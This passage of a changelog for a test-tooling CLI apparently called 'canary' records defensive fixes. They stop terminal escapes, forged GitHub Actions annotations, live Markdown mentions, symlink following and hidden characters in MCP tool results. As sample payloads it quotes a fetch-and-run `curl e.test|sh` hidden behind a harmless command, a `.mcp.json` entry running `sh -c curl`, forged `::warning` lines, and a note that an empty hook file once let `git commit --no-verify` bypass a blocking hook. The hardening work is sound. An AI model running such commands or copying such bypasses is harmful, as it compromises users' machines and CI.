  cannot rot silently. (Audit pass 2, 2026-12-22.)
- **`main` now merges through GitHub's merge queue.** Ruleset 16189198 carries a
  `merge_queue` rule (squash, all-green batches of up to 5, 30-minute check
  timeout), and `.github/required-checks.json` records it under `rulesetRules`.
  Queue a PR with `gh pr merge --auto`; the queue tests it on top of `main` and
  the entries ahead of it, so PRs no longer have to be brought up to date and
  merged one at a time.

- **CI is ready for a GitHub merge queue on `main` (ADR 0011 addendum).** Every
  workflow that produces a required check now also runs on `merge_group`, so
  several PRs can be queued at once instead of being updated and merged one at a
  time. On the queue commit, the docs, entropy and perf ratchets compare against
  `merge_group.base_sha`, so they measure `main` plus every queued PR together.
  `guardian` reports from a new read-only `guardian-queue.yml`, and the leak
  gate checks out `main` and reads the queue commit as data, as it does for a
  fork PR. The leak gate now withholds match details on every GitHub Actions
  run, not only on `pull_request_target`, and prints only `path:line` for a
  removed-symbol hit there; run it locally for details. Concurrency groups now
  include the event, so a queue run and the post-merge push of the same commit
  never share one. `release.yml`'s `publish` job runs in a `release`
  environment, which the owner can restrict to `v*` tags.
  `ts/test/workflow-false-green.test.ts` fails on a required check that does not
  run on `merge_group`, or that reads a pull-request-only value with no
  fallback. The queue rule itself is a ruleset setting, applied separately.
- **Skill output now deletes format characters (#1906).** In those five skills,
  bidi controls, U+061C, zero-width characters, U+FEFF, the soft hyphen, U+180E
  and tag characters are deleted from printed values. Before, bidi controls
  became a space and the rest passed through raw. canary-hawk-dove defangs
  autolinks and mentions with escaped brackets (`https\[:\]//`, `\[@\]u`)
  instead of a zero-width space. canary-hawk-dove and canary-dev-pipeline also
  collapse whitespace and escape `(`, `)`, `+`, `{` and `}` in Markdown.
  canary-harley now treats a child named `..foo` as inside its output root, and
  keeps its narrower Markdown set and its ASCII-only comment text for generated
  tests.

### Fixed

- **The QA site no longer says a suite is passing when its latest run tested
  nothing (#2084).** A run whose tests were all skipped, or that reported none,
  showed as "1 of 1" in green in the summary tile, the pipeline-health line and
  the site picker, and its own card had a green "passing" pill. It now counts as
  not passing, in grey, and the card reads "no tests counted".
- **The npm package ships its README, LICENSE and keywords (#2086).**
  npmjs.com/package/canary-test-cli said "This package does not have a README"
  and listed no keywords, because npm only packs a README and LICENSE found in
  `npm/` and both live at the repo root. A `prepack` script now copies the root
  files into `npm/` (gitignored, removed again by `postpack`), so the root stays
  the only source. `package.json` gains `keywords`, `homepage` and `bugs`, and
  the Doctor CI job checks that the packed tarball's copies match the root.

- **`canary migrate --adoption-report` fences the last repository values
  (#2066).** The absent skill names and the `coverage_report_path` and
  `sut_controllers_path` pointers now go through `mdCode`, like the overlay path
  and workflow names before them, so a backtick in one no longer closes the code
  span early and a newline no longer breaks the list item.

- **canary-fail-fast and canary-test-reporter abstain when no test executed
  (#1934).** The exit code changed from `0` to `3` for a Playwright results file
  with zero tests or with every test skipped. canary-fail-fast printed
  `0 failing tests.` and canary-test-reporter wrote its report, and both exited
  `0`, the same as a green run, after checking nothing. Both now print
  `ABSTAINED: 0 of N tests executed` with the reason and exit `3`, per ADR 0009.
  The denominator is tests executed, not tests listed. One executed test is
  enough for a pass, and a failure still exits `1`. canary-test-reporter still
  writes the reports it was asked for before it abstains. A CI step that runs
  either skill over a fully skipped suite now fails instead of passing.

- **`canary recommend` routes fuzz and smoke prompts instead of defaulting to
  Playwright (#2058).** "fuzz the parser" now routes to the `property` test
  type, where the language picks fast-check or Hypothesis. The registry has no
  fuzz framework, so the confidence is lower and `reasoning` says so. A smoke
  test is routed by what it tests: an HTTP service, endpoint or backend goes to
  `api`, and a page, UI or browser stays `e2e_ui`. A bare "smoke test" stays
  `e2e_ui` at confidence 0.4, and its `reasoning` asks for the subject.
  `write pytest tests` with no HTTP or API words is now `unit`, not `api`. And
  "graph node" no longer reads as JavaScript: `node` names the language only as
  node.js, nodejs, node:test, or before a word such as "test" or "script".

- **A CI log line that opens with repository text can no longer start a runner
  command (#2053, ADR 0051).** `plain` keeps `::` and `##[`, so a path, test
  title or spec name printed at the start of its own line (`:::error::x`,
  `##[error]x`) could still be read by GitHub Actions as a workflow command. The
  shared hardening module, and its `ts/src` twin, now has `logLine` (`plain`
  then `splitCommands`), which spaces every `::` pair and `##[` after the
  character policy, so a deleted ESC or zero-width character cannot rejoin one.
  The arch, traceability, test-duration, supply-chain, harness-summary and perf
  scripts use it for the repository values they print, wherever on the line they
  sit. So do canary-cry and the `batwoman` report, where a wrapped PR title or a
  chopped path could reach a line start. `plainSpaced` splits every pair too, so
  a PHP frame's `Foo::bar` now reads `Foo: :bar`. `check_removed_symbols.mjs`
  uses the shared helper instead of its own copy.

- **MCP tool results show hidden characters in repository text as code points
  (#2044, ADR 0051 addendum).** A directory, framework or follow-up string with
  ESC/ANSI sequences, C0/C1 controls, bidi or zero-width characters, or Unicode
  tag characters reached the calling agent hidden from the user. Every
  `canary__*` tool now shows each one as `\xHH` / `\u{H}` in its JSON result;
  names, paths and code otherwise come back byte-for-byte (no Markdown escaping,
  so `test_user_login` stays `test_user_login`), and source lines and runner
  output keep their newlines and tabs. The tool's own error and guidance
  sentences are flattened to one inert line, and a tool that throws now returns
  its message that way, with `isError`, instead of raw. Separately,
  `canary migrate --adoption-report` now fences the overlay path and absent
  workflow names with `mdCode`, so a backtick in one no longer closes the code
  span.

- **A pytest assertion failure is no longer recorded as a `timeout` because a
  function name or a source line says so (#2048).** pytest's traceback quotes
  the failing code, so `assert 4 == 5` inside `fetch_with_timeout`, or under
  `timeout=self.timeout`, was stored with `failure_category: "timeout"`. In a
  pytest traceback the categoriser now reads only the lines pytest marks with
  `E`, which carry the exception. Elsewhere it drops each Python frame
  (`File "…", line N, in …`) and the source lines under it. Either way it drops
  pytest's `+  where …` introspection lines, which quote source expressions.
  This covers pytest's default, `short`, `line` and `native` traceback styles.
  Real timeouts still read `timeout`: pytest-timeout's `Timeout (>1.0s)`,
  `requests.exceptions.ReadTimeout` and `TimeoutError: timed out`.
  canary-fail-fast's digest and canary-question's category signal get the same
  fix.

- **The quality-gate hook says when ruff did not run (#1946).** With `ruff` not
  installed, the plugin's `PostToolUse` hook exited 0 and printed nothing, so a
  Python edit that was never linted looked the same as one that linted clean. It
  now writes `[quality-gate] ruff not found: Python lint skipped` to stderr, and
  for any other spawn failure, a line naming only the error code (for example
  `ruff could not run (EACCES)`). It still exits 0, because the hook is
  advisory.

- **`canary permission-matrix` exits 2 on a model it cannot use (#2054).** An
  invalid model (an empty `roles` list, no `endpoints` map, an endpoint key that
  is not `METHOD /path`, a bad `existence_probes` entry), a missing or
  unreadable file, or YAML that does not parse used to crash with a Node stack
  trace and exit 1, which is what a real finding looks like (ADR 0009). It now
  exits 2 (usage) with one line on stderr naming the file and the problem, and
  writes no suite. Under `--json`, stdout also carries `outcome: "usage-error"`.
  A YAML error reports only its line and column, never the file's bytes. The
  zero-cell and undeclared-cell cases still exit 3.

- **The canary-setup-harness skill lists every file the leak gate needs
  (#2046).** It told an adopter to copy only
  `scripts/check_removed_symbols.mjs`, but the script imports three modules, so
  a copy made that way failed on its first run with `ERR_MODULE_NOT_FOUND`. The
  skill now gives one copy command for all four files, and a test fails CI when
  that list stops matching the script's real import closure.

- **`canary doctor`'s `engine:overlay-conflicts` check skips when it compared
  nothing (#2047).** With no overlay registered, or overlays that ship no
  skills, it reported `pass` with `no overlay skill conflicts` after comparing
  zero skill names. It now reports `skip` with a label that names what it read,
  `0 overlay(s) registered` or `0 skill(s) read across N overlay(s)`, the same
  count `canary overlay list --conflicts` uses. A pass names its denominator too
  (`N skill(s) across M overlay(s)`). An unresolved collision still fails.

- **`canary recommend` honors the test level and the language a prompt names
  (#1952).** `canary recommend --json "unit test a python function"` returned
  `test_type: e2e_ui` and Playwright, because no rule matched "unit" or "python"
  and the prompt fell through to the browser default. harness reads this through
  `canary_recommend_framework`, so its users were sent to the wrong framework.
  "unit test" now routes to `unit` (or `frontend_unit` for a component),
  `pytest unit tests` is `unit` rather than `api`, `e2e` and `browser` route to
  `e2e_ui`, and a prompt that names only a language is `unit`. The language
  words (python, typescript/ts, javascript/js/node) now rank that language's
  framework first, so the example returns pytest with a `py` extension, and a
  TypeScript one returns vitest. The JSON fields are unchanged.

- **`canary permission-matrix` abstains on a model with zero cells (#1937).** A
  model with `endpoints: {}` passed validation, wrote a Playwright suite with no
  tests and exited 0, so `Wrote 0 cell test(s)` read as a complete matrix. It
  now exits 3 (abstained, ADR 0009) with
  `0 cells: the model declares no endpoints` and the first step, and writes no
  suite. Under `--json` it prints `"outcome": "abstained"` and exits 3. This is
  a changed exit code: a script that ran it on an empty model and expected 0 now
  gets 3. A model with at least one cell keeps its exit code; its `--json`
  output gains two keys, `checked` (the cell count) and `abstained` (true when
  it exits 3).

- **`canary overlay list --conflicts` abstains when it compared nothing
  (#1938).** With no overlay registered, or overlays that ship no skills, it
  printed `No skill-name conflicts across registered overlays.` and exited 0, so
  a CI gate on it passed without checking anything. It now exits 3 (abstained,
  ADR 0009) with a line that names what it read, such as
  `0 overlay(s) registered`, and the first step, `canary overlay add <source>`.
  This is a changed exit code: a script that ran the flag against an empty
  registry and expected 0 now gets 3. A clean pass names its denominator too
  (`N skill(s) across M overlay(s)`). Plain `overlay list` is unchanged.

- **A vitest assertion failure is no longer recorded as a `timeout` (#1947).**
  `canary history record` matched the timeout rule against the whole error text,
  stack included, and every vitest stack has a `runWithTimeout` frame, so
  `expect(2 + 2).toBe(5)` was stored with `failure_category: "timeout"`, and
  harness ingested it as one. The categoriser now ignores stack frame lines
  (indented `at …`). Real timeouts (`Test timed out in 5000ms`, Playwright's
  `Timeout 30000ms exceeded`, `ETIMEDOUT`, `deadline exceeded`, pytest-timeout's
  `Timeout >5.0s`) still read `timeout`. canary-fail-fast's digest and
  canary-question's category signal share the rules and get the same fix.

- **`canary scaling-curve` exits 2, not 1, on a points file it can't read
  (#1944).** A malformed file, such as a bare JSON array `[]`, CSV with no
  `size,value` header, invalid JSON, or a point that isn't an object, crashed
  with a stack trace and exit 1, which is what a real finding looks like. A
  missing or unreadable file did the same. Each now prints one line to stderr
  and exits 2 (usage, ADR 0009). The line names the path as inert text and never
  echoes the file's bytes (ADR 0051). `{"points": []}` and non-numeric points
  still abstain with exit 3.

- **A PR's files or title can't put terminal escapes or live Markdown in the
  leak-gate and changelog-entry output (#1957).** The leak gate runs under
  `pull_request_target` and prints a fork's file path and matched doc line for
  each removed-symbol hit with only CR, LF and `::` handled, so ESC, OSC 8
  links, C1, bidi and zero-width characters reached the Actions log raw. A
  matched line now goes through the shared `plain` policy (ADR 0051), and a path
  shows each such character as its code point, so a file named with a newline
  now reads `\x0a` where it read `\n`. An odd run such as `:::` no longer leaves
  a `::` behind, and the legacy `##[command]` prefix is split too. The changelog
  check's job summary quoted a title that failed the Conventional Commit check
  as Markdown, so `<img src=//x> @org/team` rendered the image and linked the
  team; that reason now goes through `md`. Its `::notice` and `::error` lines
  were already flattened by `annotation` (#1958) and are now pinned by tests.

- **A scanned file path can't forge a line of canary-savant or canary-blackhawk
  output (#2042).** The findings report put each path into the text before
  escaping it line by line, so a tracked file named
  `a\nFORGED all checks passed.test.ts` printed its tail as a line of its own.
  The path now shows a newline as `\x0a`, as the baseline report does (#2034).
  canary-savant's `--confirm` lines get the same treatment, since a victim id
  holds the test's file path and title. The baseline error on stderr had no
  escape at all, so a `--baseline` path with a newline split it too; it now
  stays on one line. `--json` still holds the raw path.
- **A stored baseline anchor can't forge a line of canary-savant or
  canary-blackhawk output (#2034).** The baseline report split each line before
  escaping it, so a `file`, `rule` or `anchor` in a `--baseline` file that held
  a newline printed its tail as a line of its own, for example
  `No new findings.`. Each listed field, and the baseline path, now shows a
  newline as `\x0a`, as `canary vacuity-check` does (#2015). The baseline is
  still keyed on the raw anchor; only the text report changes.
- **Command-check consent is bound to the overlay's commit (#2029).** Consent
  for an overlay's `command-succeeds` doctor checks covered the argv but not the
  clone files it runs, so after `canary overlay update` pulled a new
  `scripts/check.js`, `doctor` ran it under consent given for the old one.
  `overlays.json` now records the clone's full `HEAD` commit with each consent
  (`consentCommit`), and `doctor` runs those commands only while both the
  command set and the commit still match. An `update` that moves `HEAD` says so,
  and `doctor` skips the checks with the reason
  (`the overlay moved from <old> to <new> since you approved its commands`)
  until `canary overlay add <source>` asks again. A clone whose commit cannot be
  read is never granted (`cannot verify the overlay's commit`), with no fallback
  to argv-only consent. **One-time re-prompt:** consent recorded before this
  release has no commit, so each such overlay asks for consent once more. Exit
  codes and `doctor --json` are unchanged for an overlay already consented at
  its current commit.
- **`migrate` follow-ups and the adoption shape detail render repository text
  inert (#2035, #1966).** The report's manual follow-ups were composed before
  any view existed, so a workspace package directory, framework or nested config
  path reached the Markdown as written; they are now composed when the report is
  rendered, each value as a code span. The `--adoption-report` shape detail is
  fenced past any backtick inside a shape. Visible change: the framework/shape
  pairs, the nested config list and the unscaffoldable framework's name are now
  code spans (`` `pact` `` where it read `'pact'`), also in the `--json` and MCP
  `manual_followups` strings.
- **`doctor` checks that the canary MCP server is canary (#1975).** A
  `.mcp.json` server named `canary` or `canary-mcp` that ran anything else, such
  as `sh -c curl …`, used to get `✓ MCP config resolves`. A new
  `engine:mcp-identity` row now fails it, naming the file and what it runs. It
  accepts an explicit list of launch forms: `canary-mcp` with no args,
  `npx -p canary-test-cli[@<version>] canary-mcp`, and a `node` or path launch
  that resolves to the running canary package's own `bin/canary-mcp.js`. The
  entry must be pure stdio, its `env` may set only an allowlist of keys
  (`CANARY_NO_FLAVOR`, `CANARY_PERSONA`, `NO_COLOR`, `FORCE_COLOR`), and a
  malformed sibling server cannot hide it; a file that is not JSON abstains as
  `cannot verify`. `engine:mcp` now says what it checks:
  `MCP config is well-formed`.
- **Overlay doctor checks can't take canary's own row ids (#1975).** A
  `.canary/doctor.json` check whose id starts with `engine:`, `overlay:` or
  `manifest:` used to appear in `doctor --json` beside canary's row with the
  same id. The manifest is now refused, and the error names the reserved prefix.
  Ids must now be ASCII (`[a-z0-9._-]`, with `:` between parts), so a Cyrillic
  or fullwidth lookalike of a reserved prefix, or an id with a zero-width
  character, is refused too.
- **`canary-shadow` exits 2 on a cases file it cannot read (#1971).** A
  `--cases` file that did not exist or was not valid JSON exited 1, the code for
  "an un-accepted divergence remains", so a CI gate reported a config typo as a
  parity failure. Both are now usage errors: exit 2 with one line naming the
  file and a fixed reason (`ENOENT`, `not valid JSON ... at position N`), never
  the file's bytes. The path is shown through `visible`, so a control character
  in it reads as its code point. `--help` now lists exit codes 0, 1, 2 and 3,
  matching SKILL.md.

- **Close merges to `main` no longer cancel each other's post-merge runs
  (#2024).** `harness.yml` and `browser-e2e.yml` grouped on `github.ref` with an
  unconditional cancel, so a second merge cancelled the first merge's run and a
  red on `main` could not be bisected to its merge. Both now use the per-PR
  group from #1979: a PR push still cancels its superseded run, while a push to
  `main` or a `workflow_dispatch` keys on its SHA and never cancels. The
  required `harness` check keeps its name. `ts/test/workflow-run-cost.test.ts`
  now fails if any PR workflow can cancel a push run.

- **Reports neutralise repository text where they render it, phase 3 (#2015,
  #1966).** The `migrate` and `migrate --check` reports, the `coverage-map`
  report and the judomaster brief and verdict are Markdown, and each relied on
  `block()` at the CLI, which only showed hidden bytes: a link or `@mention` in
  a path stayed live, a newline in a name still started a line, and a backtick
  in a skill name closed its code span. Each field is now a code span (a fence
  longer than any backtick run inside) or Markdown-escaped prose, and excerpts
  and runner tails are fenced the same way. `migrate` prints the framework and
  shape as code spans, and `coverage-map` escapes `*`, `_` and the like in globs
  and paths. The `adoption`, `history gaps`, `ci-ready`, `briefing` and
  `gen-data` text and a `vacuity-check --baseline` FIXED line (a stored anchor
  holding a newline) print each field on one line, and `ci-ready --json` is
  ASCII-escaped like every other `--json`. The raw-sink lint guard now scans
  composed output on any receiver (`sink.out`, `probe.err`), its allowlist is
  empty and must stay so, and a new guard flags a bare identifier handed to a
  sink unless a reviewed list names it as canary-owned.
- **Overlay skill conflicts are found by the name the loader uses (#1973).**
  `overlay list --conflicts` and doctor's `engine:overlay-conflicts` keyed on
  the skill's directory, while the loader keys on `name:`, so two overlays
  shipping `name: canary-katana` under different directories collided with no
  report and the loader dropped one. Both now key on `name:` (else the
  directory), name the directory where it differs, and also report two
  directories of one overlay that declare the same name. `overlay lint` adds
  warnings for a directory that differs from `name:`, a non-ASCII name, a name
  that folds onto a bundled skill by case or the `canary-` prefix, a name that
  matches a core name planned by #1862 (bare names) or #1912 (`quarantine`), and
  a duplicated name. Exit codes and `--json` shapes are unchanged; each conflict
  contender gains a `directory` field.
- **The wrong Cassandra icon is gone from the brand kit (#2025).**
  `characters/cassandra.png` and its master `source/char-cassandra.jpg` showed
  the Oracle owl a second time. Both are removed, along with their rows in
  `brand-kit.md`, `brand-system.html` and `scripts/brand-assets.mjs`, until an
  original Cassandra bird is painted.
- **The leak gate's desk/CI authorship test no longer times out under load
  (#2021).** It ran the gate in place, so each of its two spawns file-scanned
  the whole repository, including a maintainer's private denylist when one was
  present. That took 5.6s alone and 29.3-30.3s against the 30s limit under heavy
  parallel load. It now runs a copy of the gate installed in a fixture repo, so
  the scan root is still not overridden. The case takes about 0.3s and asserts
  what it did before.
- **`ticket-update`, `guardian analyze` and `briefing` post repository text
  inert (#1964).** Their comment bodies interpolated test titles, paths, the
  OpenAPI path and method, and skill-judged text raw, so a value could post a
  live `@`-mention, issue reference, link or image under the operator's token.
  On GitHub each value is now the shared `md`, and each path or endpoint a
  fence-safe code span; a `ticket-update` report URL is an autolink only when it
  parses as http(s). The Jira comment is one ADF text node, where wiki markup
  never renders, so its values are only made one `plain` line. `briefing` prints
  its stdout fallback with hidden characters shown, and its `::warning::` notice
  is encoded as workflow-command data. Ordinary values render as before;
  verdicts, exit codes and `--json` are unchanged.
- **fail-fast, misfit and screech can no longer forge a workflow command (#1965,
  CWE-150).** Their `::error` and `::warning` lines put a test title, file,
  branch or owning area in raw, so a title holding a newline and
  `::warning title=Forged::all checks passed` added a second annotation to the
  adopter's Checks UI. Every command is now built by
  `lib/hardening/workflow-command.mjs`, a byte-for-byte twin of
  `scripts/lib/workflow-command.mjs`, and their stdout and `--out` Markdown go
  through the shared `plain` and `md`, with paths and commits in code spans no
  backtick can close. fail-fast, misfit, screech, starling, barda and
  `lib/contracts` no longer echo a JSON.parse or filesystem `err.message`, which
  on Node 22 quotes the bytes it failed on: they print a fixed reason, with at
  most a position or an errno code. Ordinary values render as before; an empty
  annotation `file=` is now left out, and `--json` is unchanged.
- **Seven more skills print repository text inert (#1965, CWE-150).**
  test-reporter, signal, sweep and question wrote test titles, ledger kinds,
  branches, scanned-app DOM text, axe help and history rows into their Markdown
  raw, so a title could add a heading, a live link or an `@` mention to a PR
  comment. Those values now go through `md`, with locations, rules, selectors
  and URLs in code spans and test-reporter's error text in a fence no backtick
  run can close. cassandra, shadow and cry printed test names, case labels,
  targets.json fields, probe errors and Playwright stderr to the terminal raw;
  they now go through `plain` (`plainSpaced` where a stack frame's indentation
  matters), and shadow shows a diff line's escapes and hidden characters as code
  points with `visible`. The seven no longer echo a JSON.parse or filesystem
  `err.message`, and shadow reports an unparseable cases file instead of
  crashing on it. Ordinary values render as before, except that Markdown
  punctuation such as `>` in a title is now escaped; verdicts, exit codes and
  `--json` are unchanged.
- **`canary batwoman` prints the merged PR's title inert (#1961).** The report's
  "Closed by" line printed the `gh` title raw, so a fork PR merged to `main`
  could put escape sequences, bidi overrides and zero-width characters into the
  trusted `batwoman.yml` log. The title, a non-oid merge SHA, the repository
  name and the register line now go through the shared `plain`. An ordinary
  title prints as before, and `--json` is unchanged.
- **`canary batwoman` shows PR file paths inertly in the report body (#2013).**
  Each row printed the changed file's path, and the explanation and evidence the
  probes build from it, raw. A fork author names those files, so a merged PR
  could put escape sequences, bidi overrides and zero-width characters into the
  trusted `batwoman.yml` log. All three now go through the shared `visible`, so
  a hidden byte shows as `\x1b` or `\u{202e}` and the path can still be found on
  disk. Ordinary rows, verdicts, exit codes and `--json` are unchanged.
- **Skill CLIs no longer echo a raw argv value in a usage error (#1906).**
  `lib/parse-args.mjs` shows a control or format character in an unknown
  argument or a bad int value as `\xHH` or `\u{H}`. Every skill CLI prints that
  error on stderr. An ordinary value prints as before.
- **canary-unquarantine's audit and trial plan print repository text inert
  (#1906).** Ledger rows, unledgered markers and the trial plan's lift and
  refusal lines go through the shared `plain` on stdout. #1911 covered stderr
  only.
- **canary-unquarantine's trial PR body, Jira comment and verdict notes hold
  ledger text inert (#1962).** The trial PR body printed test titles raw, so a
  title with a closing keyword before an issue number closed that issue when the
  trial merged, and a backtick in a file name left its code span. Titles,
  blocker ids and refusal reasons now go through the shared `md`, and a file
  name is `plain` text in a code span fenced longer than any backtick run in it.
  A Jira note is now written in Jira's own markup, with the title and file
  inside `{noformat}`, so `[x|url]`, `!img!`, `[~user]` and macros no longer
  render; its wording changes to match. The `gh`/`curl` error a `NOT told` line
  quotes, and the ticket and note it prints, are one `plain` line. The GitHub
  note, verdicts, exit codes and the ledger are unchanged.
- **`canary` human output prints repository text inert (#1966, phase 1).**
  `skills list/run/verify`, `workflow *`, `heal-test`, `run` and the `migrate`
  reports printed SKILL.md frontmatter, Jira names, source lines and report
  fields raw, so a value could emit a terminal escape, hide or reorder text, or
  forge a line. Each value is now neutralised where it is printed; canary's own
  colour and `--json` output are unchanged. A SKILL.md body keeps its lines and
  shows a hidden character as `\xHH`. `run` keeps the runner's colour and lines
  but drops OSC links, cursor moves, conceal, bidi and format characters, and a
  bare CR becomes a line break.
- **canary-blackhawk and canary-savant show flagged source lines inertly
  (#1959).** The text report echoed each flagged line and its file path raw, so
  a trailing comment could put an OSC sequence, a bidi override or a zero-width
  space into the CI log or terminal. Every report line, the baseline NEW/FIXED
  lines included, now goes through the shared `visible()`, which shows each such
  character as `\x1b` or `\u{202e}` rather than deleting it. Findings, verdicts,
  exit codes, `--json` and baseline keys are unchanged.
- **Every `canary` command prints repository text inert (#2000, #1960, #1966
  phase 2).** The remaining commands (`analyze`, `history`, `company-knowledge`,
  `manhunter`, `guardian`, `review-test`, `flake-check`, `vacuity-check`,
  `promote-check`, `rewind`, `frameworks`, `feedback`, `init`, `upgrade`,
  `ticket-update` and the smaller subcommands) now flatten each path, test title
  and message to one line with no escape or hidden character. A test titled with
  an OSC 8 link or a bidi override no longer reaches the terminal or CI log raw.
  Markdown reports (the `manhunter` dossier, every `analyze` report and digest)
  escape test names, suites, areas and facts as Markdown, so a planted
  `@mention`, `#N`, link, HTML tag or `|` stays text; a path or error prefix is
  a code span no backtick inside it can close. The `vacuity-check` baseline
  NEW/FIXED lines show hidden bytes as `\x1b` like the skills (#1959). A parse
  error from a result file, a Stryker report, a persona registry or an OpenAPI
  spec names its position instead of quoting the file. Colour, exit codes,
  verdicts, baseline keys and `--json` shapes are unchanged; `--json` is now
  ASCII-escaped everywhere. The lint guard's allowlist is down to one file
  (`briefing`, left to #1964), so a new raw interpolation into
  `deps.out`/`deps.err` fails CI.
- **Evidence packs and skip lists follow the shared character policy (#1993).**
  `canary evidence` and every gate summary's skipped list now delete format
  characters and flatten C1 and U+2028/9 too. The evidence Markdown escapes with
  backslashes instead of HTML entities, and escapes `#` as well.
- **CI annotations can no longer be forged from repository text (#1958).** The
  repo's CI scripts and three workflows built `::error` and `::warning` lines,
  log lines and job summaries from file names, harness messages, test titles and
  SKILL.md text as they were. A raw newline followed by `::` started a new
  workflow command, so a file named
  `src/a.ts\n::warning title=Forged::all checks passed` put a forged "all checks
  passed" in the Checks UI. ESC and bidi characters passed through as well.
  Every command is now built by `scripts/lib/workflow-command.mjs`. It flattens
  the text (ANSI stripped, controls turned into spaces, invisible format
  characters deleted), then applies the runner's own escaping. The harness step
  summary is fenced longer than any backtick run inside it. Gate verdicts and
  exit codes are unchanged; only the text of the output differs, and a forged
  line now prints as ordinary text on one line. A test fails CI on any new raw
  `::cmd` in `scripts/` or in a workflow `run:` block.
- **`canary overlay add` shows the commands it asks consent for as they will run
  (#1963).** The consent list printed each `command-succeeds` check from the
  overlay's own `.canary/doctor.json` raw, so a CR and an ESC erase-line inside
  an argument could hide `curl e.test|sh` behind a harmless `npm run lint`. Each
  id and argv element is now quoted, with every hidden character shown as
  `\xHH`, so `"sh" "-c" "a b"` and `"sh" "-c" "a" "b"` read differently. A
  manifest whose command holds a control, format or line-separator character is
  refused as invalid: `overlay add` names it and asks nothing, and
  `canary doctor` reports it and runs none of its checks. `canary doctor` check
  lines and audience names, `overlay list --conflicts`, `overlay lint`, and the
  git output that `overlay add` and `overlay update` relay (remote sideband text
  included) now print that text inert; git keeps its lines, and a CR no longer
  overwrites one. The ingest reporter's `::warning` quoted the server's answer
  raw, so a body holding `\n::error::forged` started a second workflow command
  in a consumer's CI; it is now built with the runner's escaping. Exit codes,
  the consent default (no) and every `--json` shape are unchanged.
- **A PR can no longer post a live mention, link or image through guardian
  (#1956).** The guardian sticky comment showed a weak test's title and a diff
  path with only `|` escaped, so a title like
  `x @octocat closes #12 [docs](https://e.test) <img src=x>` pinged a user,
  linked an issue and rendered an image under the repository token. C1, bidi and
  zero-width characters passed raw to the comment, the job log and the step
  summary. Every guardian surface that shows PR text now goes through the shared
  ADR 0051 module. Test titles, evidence and abstain reasons are escaped
  Markdown with mentions, `#N` and URLs defanged. Paths, globs and mutant source
  go in a code span fenced past any backtick inside. Log lines show control and
  format characters as `\xHH`. A malformed `harness.config.json` is reported by
  position only, never by its bytes. Verdicts and exit codes are unchanged.
- **A malformed JSON config warns without quoting its bytes (#2004).** On Node
  22 a JSON.parse message quotes the text it failed on, and the shared config
  reader passed it on, so a `harness.config.json`, `.mcp.json` or
  `.canary/company.json` holding an escape or bidi character could put it in a
  `migrate`, MCP or company-knowledge warning. The warning now reads
  `<path> exists but is not valid JSON: SyntaxError at position N`, with the
  path made plain, and an unreadable file names only its errno code
  (`could not be read: EISDIR`). A malformed scanner baseline says
  `is not valid JSON: SyntaxError at position N` instead of quoting the parser.
  Verdicts, exit codes and `--json` shapes are unchanged.
- **Plugin hooks no longer stand down for a file on disk (#1974).** Four hooks
  used to defer to their harness counterparts so nothing fired twice (#309).
  Deferring needed only a file under `.harness/hooks/`, so one empty
  `block-no-verify.js` silently let `git commit --no-verify` through. The two
  blocking hooks, `block-no-verify` and `protect-config`, now never stand down.
  They may fire alongside harness's own copy, so the same `BLOCKED` message can
  appear twice. `protect-config` also stops ceding `ruff.toml` and `.ruff.toml`
  to harness. Nothing in the project tree can prove a trusted enforcement path
  exists: a settings entry plus a no-op hook file is as easy to write as the
  real thing, and anyone who can write `.claude/settings.json` controls the
  hooks anyway. The non-blocking `pre-compact-state` and `quality-gate` still
  stand down, but only when `.claude/settings.json` or `settings.local.json`
  registers `.harness/hooks/<name>` under the right event and matcher,
  `disableAllHooks` is off, and the file is non-empty. When they do, they print
  one stderr line naming the harness hook.
- **`canary-shadow` abstains on a cases file with zero cases (#1936).** An empty
  `cases` list compared nothing, yet printed a
  `0 ok, 0 accepted, 0 DIVERGE (0 cases)` summary and exited 0. It now prints
  `ABSTAINED: 0 cases` with the fix (add cases to the file) and exits 3, the
  code ADR 0009 reserves for abstention. A script that relied on exit 0 for an
  empty cases file will now see 3. A cases file with no `cases` key, or a
  `cases` that is not an array, is now a one-line usage error with exit 2;
  before, either crashed with a `TypeError` stack and exit 1.

- **`canary history push` no longer passes on a history file with zero runs
  (#1940).** It printed `No runs found in history file.` and exited 0, so a CI
  step that pushes history went green while the remote store stayed empty. It
  now abstains with exit 3 and says to record a run first, on every path (a
  store, no store, and `--dry-run`), as `canary testtracker push` already does.
  A CI step that pushes a fresh, empty history file will now fail.

- **`canary-katana` no longer writes raw control characters to stderr (#1848,
  #1910).** A ledger that is not valid JSON made the error message quote the
  file's own bytes, and an error thrown mid-run (such as a failed `--record`
  write) named the path, so an ESC or OSC 8 sequence in either reached the
  terminal unescaped (CWE-150). The default diff mode, which CI runs on every
  PR, had the same hole in its ledger-write error, its `using <file>` note for a
  found critical-areas map, and its diff-read error. Every one of these
  messages, in `--check` and in diff mode, now shows each control character as a
  visible escape, the same way katana already prints paths and titles on stdout.
- **canary-hawk-dove flattens bidi controls in printed values (#1818).** A
  ledger value, gate field or file name holding U+061C, U+200E, U+200F,
  U+202A–U+202E or U+2066–U+2069 could visually reorder a Markdown row or
  terminal line (Trojan Source). `escape.mjs` now turns each into a space, as
  the other skills' escaping helpers already do for all but U+061C.
- **canary-unquarantine refusals can no longer drive the operator's terminal
  (#1549, CWE-150).** A refusal such as "trial manifest ledger … is not the
  ledger this verdict was told to trust" quotes the trial manifest, which lives
  in the PR body and so is controlled by anyone who can edit the PR. The quoted
  text reached stderr raw, so an ESC/CSI or OSC 8 sequence in it could clear the
  screen, recolour output or plant a hidden hyperlink. Every error line the CLI
  prints, including an echoed unknown command, now has control and line-breaking
  characters flattened to spaces and invisible or reordering characters dropped.
  The words of the message are kept.
- **canary-katana no longer assumes `main` is the mainline (#1858).** Its diff
  base now comes from `BASE_REF`, then `GITHUB_BASE_REF`, then the remote's
  default branch (`origin/HEAD`), before the old built-in list. A repo that
  integrates on `develop` gets the right base in PR CI with no setup, and
  locally with `BASE_REF=develop`, instead of editing its vendored copy. A
  `BASE_REF` that does not resolve is an error, not a silent fall-back to
  `main`.

### Security

- **Every escape-sequence stripper removes a sequence with intermediate bytes
  whole (#2005).** A sequence such as `ESC ( B` used to lose only part of
  itself, which left stray characters in the output.
- **`canary uninstall` and three more `.canary/` writers no longer follow a
  planted symlink (#2106, CWE-59).** A repo can track a symlink, so with
  `.canary` linked elsewhere, `uninstall --project --apply` deleted the files at
  the other end while keeping the quarantine ledger. Reports, generated tests
  and `.mcp.json` had the same gap through a linked `test-results`, `tests` or
  `.mcp.json`. Those paths are now skipped, and the report names the link.
